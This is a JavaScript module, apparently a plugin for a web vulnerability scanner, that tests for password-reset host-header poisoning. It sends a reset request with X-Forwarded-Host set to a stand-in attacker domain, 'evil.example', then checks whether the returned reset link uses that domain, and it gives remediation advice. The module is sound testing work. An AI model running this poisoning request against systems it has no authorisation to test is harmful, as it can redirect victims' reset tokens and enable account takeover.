'use strict';

/**
 * Password-reset host-header poisoning.
 *
 * The reset mail is built from the request Host/X-Forwarded-Host. If that value
 * reaches the link, the attacker receives the victim token: account takeover
 * with one unauthenticated request. The probe does not need to receive mail; it
 * reads the generated link from the response, which is what a load balancer or
 * debug page often leaks.
 */
module.exports = {
  id: 'reset-poisoning',
  name: 'Password-reset host poisoning',
  category: 'Browser',
  severity: 'High',
  description: 'Requests a password reset with X-Forwarded-Host set to an attacker domain, then looks for that domain in a reset link in the response. A poisoned link means the token is sent to the attacker host when the victim clicks.',
  tags: ['host-header', 'reset', 'account-takeover', 'intrusive'],
  intrusive: true,
  params: [
    { name: 'path', label: 'Reset endpoint', default: '/forgot', placeholder: '/api/auth/forgot-password' },
    { name: 'email', label: 'Victim email', default: 'victim@lab', help: 'Use an address you own on a real engagement' },
    { name: 'header', label: 'Forwarding header', default: 'X-Forwarded-Host' },
    { name: 'attackHost', label: 'Attacker host', default: 'evil.example' },
  ],
  async run(ctx) {
    const path = String(ctx.params.path || '/forgot');
    const email = String(ctx.params.email || 'victim@lab');
    const header = String(ctx.params.header || 'X-Forwarded-Host');
    const attackHost = String(ctx.params.attackHost || 'evil.example');

    const res = await ctx.http(path, { method: 'POST', headers: { [header]: attackHost }, body: { email } });
    if (!res.ok) { ctx.log(`reset request failed: ${res.error}`); return; }
    const body = String(res.body || '');
    ctx.log(`reset → ${res.status} hostInBody=${body.includes(attackHost)}`);
    if (!body.includes(attackHost)) return;
    if (!/reset|token|password/i.test(body)) return;

    const linkMatch = new RegExp(`https?://${attackHost.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')}[^\\s"'<>]*`, 'i').exec(body);
    ctx.finding({
      severity: 'High',
      title: `Password-reset token link built from ${header}`,
      endpoint: res.url,
      param: header,
      payload: attackHost,
      confidence: 'confirmed',
      evidence: {
        status: res.status,
        header,
        attackHost,
        link: linkMatch ? linkMatch[0].slice(0, 300) : null,
        sample: body.slice(0, 500),
      },
      remediation: 'Build absolute links from a configured canonical origin, never from Host or forwarding headers; reject requests whose Host is not in the allow-list before generating mail.',
    });
  },
};